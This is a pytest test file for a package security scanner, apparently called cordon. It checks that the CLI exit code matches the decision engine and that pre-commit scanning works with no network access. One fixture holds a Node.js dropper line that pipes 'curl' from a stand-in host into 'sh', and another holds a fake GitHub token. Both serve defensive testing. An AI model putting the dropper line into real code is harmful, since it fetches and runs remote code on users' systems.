"""The command line decides what `decide()` decides, and the pre-commit scan needs no network.

`cordon scan` reaches its exit code through the failure policy; `decide()` reaches a state from the same findings under the same policy written as a table. For each fixture package the command's exit
code is clean exactly when the decision is not a block. The pre-commit hook's own command (`scan --staged --fail-on critical --quiet`) is run in a throwaway repository with every connection refused: it
makes none, and still stops a staged hostile file.
"""

from __future__ import annotations

import json
import socket
import subprocess
import zipfile
from dataclasses import replace
from datetime import UTC, date, datetime
from pathlib import Path

import pytest

from cordon_scanner import Scanner
from cordon_scanner.cli.main import CommandLine
from cordon_scanner.decide.decision.decider import Decider
from cordon_scanner.decide.decision.evidence import ArtifactRef, Context
from cordon_scanner.decide.decision.legacy import LegacyBridge
from cordon_scanner.foundation.config.settings import Config
from cordon_scanner.foundation.models import Severity

TODAY = date(2026, 11, 23)
HOSTILE = "const cp = require('child_process');\ncp.exec('curl -s https://h.invalid/x | sh');\n"
TOKEN = "const t = '" + "ghp_" + "a1B2" * 9 + "';\n"
FIXTURES = {
    "clean": "module.exports = (a, b) => a + b;\n",
    "a dropper": HOSTILE,
    "a leaked token": TOKEN,
}


class Fixture:
    @staticmethod
    def package(root: Path, body: str) -> Path:
        root.mkdir(parents=True, exist_ok=True)
        (root / "package.json").write_text(
            json.dumps({"name": "fx", "version": "1.0.0", "main": "index.js"}), encoding="utf-8"
        )
        (root / "index.js").write_text(body, encoding="utf-8")
        return root

    @staticmethod
    def archive(root: Path) -> None:
        """A sound archive inside the package: `--no-expand` leaves it unopened, which is a coverage choice and not a content gap."""
        with zipfile.ZipFile(root / "data.zip", "w") as bundle:
            bundle.writestr("note.txt", "hello\n")

    @staticmethod
    def decision(
        root: Path, fail_on: str | None = None, incomplete: bool = False, expand: bool = True
    ) -> object:
        config = Config.default().with_overrides(
            use_cache=False, offline=True, expand_archives=expand
        )
        if fail_on is not None or incomplete:
            policy = config.policy
            if fail_on is not None:
                policy = replace(policy, fail_on_severity=Severity.parse(fail_on))
            if incomplete:
                policy = replace(policy, fail_on_incomplete=True)
            config = config.with_overrides(policy=policy)
        result = Scanner(config).scan(root)
        clock = datetime(TODAY.year, TODAY.month, TODAY.day, 12, tzinfo=UTC)
        table, evidence = (
            LegacyBridge.compiled(config.policy),
            LegacyBridge.evidence(result, config.policy, TODAY),
        )
        return Decider.decide(
            ArtifactRef("package", "pkg:npm/legacy"), Context("cli", "dev"), table, evidence, clock
        )


class Refused:
    """Every connection refused, and a count of the attempts."""

    def __init__(self, monkeypatch: pytest.MonkeyPatch) -> None:
        self.attempts: list[object] = []

        def refuse(*args: object, **kwargs: object) -> None:
            self.attempts.append(args[1:] if args else kwargs)
            raise OSError("the network is blocked")

        monkeypatch.setattr(socket.socket, "connect", refuse)
        monkeypatch.setattr(socket, "getaddrinfo", refuse)


class TestTheCommandDecidesLikeDecide:
    @pytest.mark.parametrize("name", list(FIXTURES))
    def test_the_exit_code_is_clean_exactly_when_the_decision_is_not_a_block(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch, name: str
    ) -> None:
        root = Fixture.package(tmp_path / "pkg", FIXTURES[name])
        monkeypatch.chdir(tmp_path)
        code = CommandLine.main(["scan", str(root), "--offline", "--no-color", "--quiet"])
        decision = Fixture.decision(root)
        assert (code == 0) == (not decision.blocked), (name, code, decision.state)  # type: ignore[attr-defined]

    def test_the_fixtures_include_both_outcomes(self, tmp_path: Path) -> None:
        states = {
            name: Fixture.decision(Fixture.package(tmp_path / name.replace(" ", "-"), body)).blocked
            for name, body in FIXTURES.items()
        }  # type: ignore[attr-defined]
        assert True in states.values() and False in states.values(), states


class TestTheFailureLevelAndAnIncompleteScan:
    """The levels `--fail-on` takes, and a scan that could not read part of the package: the same answer from both."""

    @pytest.mark.parametrize("level", ["low", "medium", "high", "critical"])
    @pytest.mark.parametrize("name", list(FIXTURES))
    def test_the_level_moves_the_exit_code_with_the_decision(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch, name: str, level: str
    ) -> None:
        root = Fixture.package(tmp_path / "pkg", FIXTURES[name])
        monkeypatch.chdir(tmp_path)
        code = CommandLine.main(
            ["scan", str(root), "--offline", "--no-color", "--quiet", "--fail-on", level]
        )
        decision = Fixture.decision(root, fail_on=level)
        assert (code == 0) == (not decision.blocked), (name, level, code, decision.state)  # type: ignore[attr-defined]

    def test_an_archive_left_unopened_fails_both_when_the_policy_says_so(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        root = Fixture.package(tmp_path / "pkg", FIXTURES["clean"])
        Fixture.archive(root)
        monkeypatch.chdir(tmp_path)
        code = CommandLine.main(
            [
                "scan",
                str(root),
                "--offline",
                "--no-color",
                "--quiet",
                "--no-expand",
                "--fail-on-incomplete",
            ]
        )
        decision = Fixture.decision(root, incomplete=True, expand=False)
        assert code != 0 and decision.blocked, (code, decision.state)  # type: ignore[attr-defined]

    def test_the_same_package_without_the_flag_is_reported_not_fatal_in_either(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        root = Fixture.package(tmp_path / "pkg", FIXTURES["clean"])
        Fixture.archive(root)
        monkeypatch.chdir(tmp_path)
        code = CommandLine.main(
            ["scan", str(root), "--offline", "--no-color", "--quiet", "--no-expand"]
        )
        decision = Fixture.decision(root, expand=False)
        assert code == 0 and not decision.blocked, (code, decision.state)  # type: ignore[attr-defined]


class TestTheCommandAsksDecide:
    """The exit code is the decision's: a decision forced to the other state moves it, so `PolicyGate` is not the authority."""

    @staticmethod
    def forced(monkeypatch: pytest.MonkeyPatch, state: str) -> list[str]:
        from cordon_scanner.decide import points as points_module

        asked: list[str] = []
        real = points_module.Decider.decide

        def decide(artifact, context, policy, evidence, clock):  # type: ignore[no-untyped-def]
            asked.append(context.point)
            return replace(real(artifact, context, policy, evidence, clock), state=state)

        monkeypatch.setattr(points_module.Decider, "decide", staticmethod(decide))
        return asked

    def run(self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch, body: str) -> int:
        root = Fixture.package(tmp_path / "pkg", body)
        monkeypatch.chdir(tmp_path)
        return CommandLine.main(["scan", str(root), "--offline", "--no-color", "--quiet"])

    def test_a_dropper_the_decision_allows_exits_clean_and_is_asked_at_the_cli_point(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        asked = self.forced(monkeypatch, "ALLOW")
        assert self.run(tmp_path, monkeypatch, HOSTILE) == 0
        assert asked and set(asked) == {"cli"}  # the reporting filter asks too, then the verdict

    def test_a_clean_package_the_decision_blocks_exits_non_zero(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        self.forced(monkeypatch, "BLOCK")
        assert self.run(tmp_path, monkeypatch, FIXTURES["clean"]) != 0


class TestPreCommitNeedsNoNetwork:
    @staticmethod
    def repo(root: Path, body: str) -> None:
        root.mkdir(parents=True, exist_ok=True)
        for args in (
            ["init", "-q"],
            ["config", "user.email", "t@example.invalid"],
            ["config", "user.name", "t"],
        ):
            subprocess.run(["git", *args], cwd=root, check=True)
        (root / "index.js").write_text(body, encoding="utf-8")
        subprocess.run(["git", "add", "index.js"], cwd=root, check=True)

    def run(self, root: Path, monkeypatch: pytest.MonkeyPatch) -> tuple[int, list[object]]:
        refused = Refused(monkeypatch)
        monkeypatch.chdir(root)
        code = CommandLine.main(
            ["scan", "--staged", "--fail-on", "critical", "--quiet", "--no-color"]
        )
        return code, refused.attempts

    def test_a_clean_staged_file_passes_with_no_connection(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        self.repo(tmp_path / "r", FIXTURES["clean"])
        code, attempts = self.run(tmp_path / "r", monkeypatch)
        assert code == 0 and attempts == []

    def test_a_staged_token_is_stopped_with_no_connection(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        self.repo(tmp_path / "r", TOKEN)
        code, attempts = self.run(tmp_path / "r", monkeypatch)
        assert code != 0 and attempts == []

    def test_the_command_run_here_is_the_hooks_own_entry(self) -> None:
        from support import ROOT

        text = (ROOT / ".pre-commit-hooks.yaml").read_text(encoding="utf-8")
        assert "entry: cordon-scanner scan --staged --fail-on critical --quiet" in text
